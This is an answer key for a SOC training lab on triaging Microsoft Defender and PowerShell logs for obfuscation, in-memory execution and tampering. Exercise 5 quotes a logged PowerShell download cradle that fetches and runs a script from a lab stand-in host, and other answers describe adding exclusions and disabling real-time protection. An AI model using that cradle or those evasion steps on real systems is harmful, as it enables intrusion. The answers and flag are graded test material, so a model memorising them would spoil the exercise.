# Answers: Antivirus Alerts and Evasion

Course: SOC-200, Module 10

Worked solutions to `lab/README.md`. Commands are given for **Track B** (the `parse-samples.py` reader,
runs anywhere) with the **Track A** equivalent alongside where it differs, since the fields and verdicts are
identical. Run the Track B commands from `lab/scripts/`.

> The flag embedded in the scenario is **`SOC200{amsi_sees_past_the_base64}`** (Exercise 5). It is
> fabricated lab data, not a real indicator.

---

## Exercise 1 — Make a real detection and read it

**Track B.** Read the EICAR pair:

```
python3 parse-samples.py ../samples/defender.xml --where "Threat Name=EICAR" --full
```

The 09:15:03 **1116** and 09:15:04 **1117** both carry `Threat Name = Virus:DOS/EICAR_Test_File`.

**Answer:**
- **1116** (threat detected): `Threat Name` **`Virus:DOS/EICAR_Test_File`**, `Detection Source`
  **`Real-Time Protection`**, `Path` **`file:_C:\Users\jsmith\Downloads\eicar.com`**.
- **1117** (action taken): `Action` **`Quarantine`**, `Status` **`Succeeded`**.

**Track A.** After `Invoke-BenignAvTest.ps1 -Eicar`, `Get-DefenderTelemetry.ps1 -Minutes 15` prints the same
1116/1117. The common gotcha: no event appears because real-time protection is off — check
`Get-MpComputerStatus | Select RealTimeProtectionEnabled`.

---

## Exercise 2 — Anatomy of a 1116

From the EICAR 1116 (`--id 1116 --full`), the five triage fields:

| Field | Value |
|-------|-------|
| Threat Name | `Virus:DOS/EICAR_Test_File` |
| Severity Name | `Severe` |
| Category Name | `Virus` |
| Path | `file:_C:\Users\jsmith\Downloads\eicar.com` |
| Detection Source | `Real-Time Protection` |

**Path scheme reading:** the `file:` scheme means the threat is a **file on disk** that was scanned (as
opposed to `amsi:` in-memory script content, `process:` a running process, or `containerfile:` inside an
archive) — so there is a concrete artifact that real-time protection intercepted and could quarantine.

---

## Exercise 3 — True positive or false positive? The PsExec hit

```
python3 parse-samples.py ../samples/defender.xml --where "Threat Name=PsExec" --full
```

The 10:41 **1116** / **1117** pair:

```
  Threat Name       HackTool:Win32/PsExec
  Severity Name     High
  Category Name     Tool
  Path              file:_C:\Program Files\CorpIT\AdminToolkit\PsExec64.exe
  Detection Source  On-Demand
  User              WS01\svc-sccm
  Action Name       Allow            (1117)
```

**Answers:**
- **Threat Name:** `HackTool:Win32/PsExec`; the prefix is **`HackTool:`** — a dual-use administration tool,
  not malware.
- **Verdict: false positive *in context*.** Evidence: (1) the path is a **signed vendor binary in
  `C:\Program Files\CorpIT\AdminToolkit\`** — a managed, non-user-writable location, not `%Temp%`/`%AppData%`;
  (2) it was found by an **On-Demand** scan under the **`svc-sccm`** deployment account, i.e. the estate's
  own software-management context, not an interactive user or an Office-spawned shell.
- **1117 Action = `Allow`:** the detection was **allowed** (an existing policy/exclusion let it run). That is
  significant because an `Allow` means Defender did *not* quarantine — if this were ever a real threat, there
  is no containment; it also tells you an allow-rule exists that an attacker could abuse, so the allow itself
  deserves review.
- **One extra check before closing FP:** confirm the binary's **hash** matches the genuine Sysinternals
  PsExec (`Get-MpThreatDetection` / Sysmon 1 `Hashes` vs known-good) and that its presence is **approved** —
  a `HackTool:` name on a renamed or hash-mismatched binary flips this straight back to true positive.
- **Why not Severity:** Severity (`High`) reflects the tool's *capability*, not whether its presence here is
  malicious; an administrator legitimately running PsExec produces the same `High`. Verdict comes from
  Threat Name prefix + path + owner + hash, never Severity.

---

## Exercise 4 — The AMSI detection

```
python3 parse-samples.py ../samples/defender.xml --where "Detection Source=AMSI" --full
```

The 11:07 **1116**:

```
  Threat Name       VirTool:PowerShell/MalCradle.A
  Path              amsi:_C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
  Detection Source  AMSI
  Process Name      C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
```

**Answers:**
- Event ID **1116**, Threat Name **`VirTool:PowerShell/MalCradle.A`**.
- The **`amsi:` Path scheme** means the detection is of **in-memory script content**, not a file on disk;
  the **Process Name** is the **script host** — here `powershell.exe` — so a PowerShell process ran content
  that AMSI scanned and flagged. Together: "PowerShell executed a malicious script in memory," with no file
  to point at.
- AMSI catches it despite base64 because AMSI scans the script **after the engine deobfuscates/compiles it**,
  in memory, just before execution — the encoding is undone by the time AMSI sees it, so the plaintext is
  what gets scanned.

---

## Exercise 5 — Recover the behaviour the obfuscation hid

```
python3 parse-samples.py ../samples/powershell.xml --id 4104 --full
```

The 11:07:52 **4104** (`ScriptBlockId` ...000002):

```
  ScriptBlockText   $c = New-Object System.Net.WebClient; $c.Headers.Add('User-Agent','Mozilla/5.0');
                    IEX ($c.DownloadString('http://cdn.updates.lab.local:8443/s.ps1'))
                    # flag SOC200{amsi_sees_past_the_base64}
```

**Answers:**
- (a) Event ID **4104** (PowerShell Script Block logging).
- (b) It is a **download cradle**: creates a `System.Net.WebClient`, downloads a script and `IEX`-executes
  it in memory (no file written).
- (c) Destination URL: **`http://cdn.updates.lab.local:8443/s.ps1`**.
- (d) Flag: **`SOC200{amsi_sees_past_the_base64}`**.
- Why 4104 is readable: the command line only ever held the base64 (`-enc`) the process was launched with,
  but Script Block logging records the script **after the PowerShell engine decoded and compiled it** — the
  same deobfuscated text AMSI scanned — which is exactly why defenders enable it.

---

## Exercise 6 — In-memory fingerprint: the remediation that failed

```
python3 parse-samples.py ../samples/defender.xml --id 1118 --full
```

The 11:09 **1118**:

```
  Threat Name        VirTool:PowerShell/MalCradle.A
  Path               amsi:_...\powershell.exe
  Action Name        Quarantine     Status  Failed
  Error Description  The system cannot find the file specified - no file resource to remediate.
```

**Answers:**
- **1118** = "Microsoft Defender Antivirus has encountered an error taking action" — the remediation
  **partially/critically failed** (1118 partial, 1119 critical).
- The field that explains it: **`Error Description`** = *"...no file resource to remediate"* (and
  `Status = Failed`).
- Why it is an in-memory fingerprint: the threat was detected via **AMSI** with a non-`file:` (`amsi:`) Path,
  so there is **no file on disk to quarantine** — the code existed only in the running PowerShell process.
  "Threat found, but nothing to remediate" is the signature of **fileless / in-memory execution**
  (T1055 / T1620); file-scanning cannot contain what never hit disk.
- Sysmon event to corroborate injection: **Event 8 (CreateRemoteThread)** — or **Event 10 (ProcessAccess)**
  or **Event 7** loading `clr.dll`/`System.Management.Automation.dll` into an unusual host (any one is an
  acceptable answer; all are in `sysmon-avdetect.xml`).

---

## Exercise 7 — Tamper fingerprint

```
python3 parse-samples.py ../samples/defender.xml --id 5007
python3 parse-samples.py ../samples/defender.xml --id 5001
python3 parse-samples.py ../samples/defender.xml --id 5013 --full
```

**Answers:**
- **5007** (11:12) — *configuration changed*: a new exclusion added,
  `New Value = ...\Exclusions\Paths\C:\Users\Public`. Defender will now ignore anything in `C:\Users\Public`.
- **5001** (11:13) — *real-time protection disabled* (`Feature Name = Real-Time Protection`): the file
  sensor is turned off.
- **5013** (11:40) — *Tamper Protection blocked a change*: `Blocked Setting = DisableAntiSpyware`; an attempt
  to disable Defender was **refused** and logged.
- **Highest fidelity: the 5013.** A 5007/5001 can occasionally be legitimate admin/change-management, but a
  **5013** means something actively tried to weaken Defender *and Tamper Protection stopped it* — there is no
  benign reason for a blocked tamper attempt, so it is near-zero false positive and both an alert and a
  thwarted attack.
- Why a new exclusion before execution is a classic pre-attack move: an `ExclusionPath` tells Defender to
  **stop scanning** that location, so the attacker can then stage and run their payload there with the AV
  deliberately blinded — carving out a safe harbour is **T1562.001 Impair Defenses** and should itself alert.

**Track A.** `Invoke-BenignAvTest.ps1 -TamperDemo` adds then removes `C:\SOC200-Lab-Benign`, producing a
**5007** pair (or a **5013** if Tamper Protection is on); read it with `Get-DefenderTelemetry.ps1`.

---

## Exercise 8 — Capstone: triage the whole scenario

```
python3 parse-samples.py ../samples/defender.xml ../samples/powershell.xml
```

(`parse-samples.py` sorts chronologically across both files.) Triage table:

| Time | Source · ID | Meaning | Verdict |
|---|---|---|---|
| 08:02:11 | Defender 2000 | signatures updated to 1.407.1234.0 | benign baseline |
| 09:15:03–04 | Defender 1116 → 1117 | EICAR test file written to Downloads, quarantined | **benign test** (TP of a test file) |
| 10:41:27–28 | Defender 1116 → 1117 | `HackTool:Win32/PsExec` in managed path, `svc-sccm`, **Allowed** | **false positive in context** |
| 11:07:52 | Defender 1116 (AMSI) | `VirTool:PowerShell/MalCradle.A`, `amsi:`, host powershell.exe | **true positive — obfuscation** |
| 11:07:52 | PowerShell 4104 | decoded download cradle → `cdn.updates.lab.local:8443/s.ps1`; flag | behaviour recovered |
| 11:09:14 | Defender 1118 | remediation failed — no file to quarantine | **true positive — in-memory** |
| 11:12:03 | Defender 5007 | exclusion added for `C:\Users\Public` | **true positive — tamper** |
| 11:13:20 | Defender 5001 | real-time protection disabled | **true positive — tamper** |
| 11:40:55 | Defender 5013 | Tamper Protection blocked disabling Defender | **true positive — thwarted tamper** |

**(a) The three-stage evasion chain:**
1. **Obfuscation** (11:07) — a base64/`-enc` PowerShell cradle whose command line was unreadable; AMSI caught
   the deobfuscated content, and 4104 shows the real behaviour.
2. **In-memory / fileless** (11:09) — the payload lived only in the process, so Defender's remediation had no
   file to quarantine (1118).
3. **Tampering** (11:12–11:40) — the actor then tried to blind Defender: added an exclusion (5007), disabled
   real-time protection (5001), and attempted to disable Defender outright (blocked, 5013).

**(b) MITRE mapping:** obfuscation → **T1027 (.010 Command Obfuscation)** (with **T1140** for the decode);
in-memory → **T1055 Process Injection** / **T1620 Reflective Code Loading**; tampering → **T1562.001 Impair
Defenses: Disable or Modify Tools**. The host throughout is **T1059.001 (PowerShell)**.

**(c) Same operation? Be honest.** The telemetry **strongly suggests** one operation — the AMSI hit, the
failed remediation, and the tamper events are all on `WS01`, within ~33 minutes, and the tamper sequence is
the natural follow-on to a payload that AMSI keeps catching. But the samples do **not prove** a single actor:
the 5007/5001/5013 config events carry **no process/user link** back to the 11:07 `powershell.exe`, so you
cannot show from this data alone that the same process or session made the changes. The honest finding is
"very likely one operation — obfuscated fileless execution followed by defense-tampering — pending
corroboration from process-creation/registry telemetry (Sysmon 1 and 12/13) tying the config changes to the
PowerShell session," which is exactly the qualified conclusion a SOC writes.

Flag (Exercise 5): **`SOC200{amsi_sees_past_the_base64}`**.

---

## Self-check quiz

1. Which event log channel holds Microsoft Defender detections, and which two Event IDs are "threat
   detected" and "action taken"?
2. What does a 1116 `Path` beginning `amsi:` tell you that one beginning `file:` does not?
3. You see a `PUA:` or `HackTool:` detection on a signed binary in `C:\Program Files\`. What is the most
   likely verdict, and what single check confirms it?
4. Why can AMSI flag a PowerShell payload whose command line was base64-encoded?
5. Which PowerShell event shows the deobfuscated script, and why is its text readable when the command line
   was not?
6. A threat is detected but the 1117/1118 shows remediation failed with "no file to remediate." What
   execution technique does that fingerprint, and why does file-scanning miss it?
7. Which Defender Event ID fires when an **exclusion** is added, and why is a new exclusion a pre-attack
   signal?
8. What does Event ID **5013** mean, and why is it higher-fidelity than a 5007 or 5001?
9. Name the three evasion families this module teaches and one telemetry fingerprint for each.
10. Why should you never upload a suspected sample to a public online scanner during triage?

### Quiz answers

1. **Microsoft-Windows-Windows Defender/Operational**; **1116** = threat detected, **1117** = action taken
   (with 1118/1119 for failed remediation).
2. `amsi:` = the threat is **in-memory script content** scanned by AMSI (no file on disk); `file:` = a
   **file** on disk that was scanned. The scheme tells you the detection modality.
3. Most likely a **false positive in context** (legitimate admin/dual-use tool); confirm by checking the
   binary's **hash** against known-good **and** that its presence is approved — a hash mismatch or renamed
   binary flips it to true positive.
4. Because AMSI scans the content **after the engine deobfuscates/compiles it** in memory, just before
   execution — by then the base64 has been decoded to plaintext.
5. **PowerShell 4104** (Script Block logging); it records the script after the engine decoded/compiled it,
   whereas the command line only held the raw `-enc` base64.
6. **In-memory / fileless execution** (T1055 / T1620); real-time protection scans *files*, and there is no
   file on disk — the code lived only in the process, so there is nothing to quarantine.
7. **5007** (configuration changed). A new exclusion tells Defender to stop scanning a location, so an
   attacker can stage and run a payload there with the sensor deliberately blinded (**T1562.001**).
8. **5013** = **Tamper Protection blocked a change** to Defender's configuration; it is higher-fidelity
   because 5007/5001 can be legitimate admin changes, but a *blocked* tamper attempt has no benign
   explanation.
9. **Obfuscation** (encoded command line + decoded 4104 / AMSI 1116); **in-memory execution** (non-`file:`
   detection, 1118/1119 failed remediation, Sysmon 8/10/7 injection/load); **tampering** (5007 exclusion,
   5001 RTP-off, 5013 blocked, AMSI-provider registry writes, or the **absence** of an expected AMSI event).
10. It leaks internal/sensitive data outside the organisation and tips off the adversary (who can watch
    public scanners for their own sample); use the **hash** for intel and analyse on-box or in an approved
    sandbox instead.
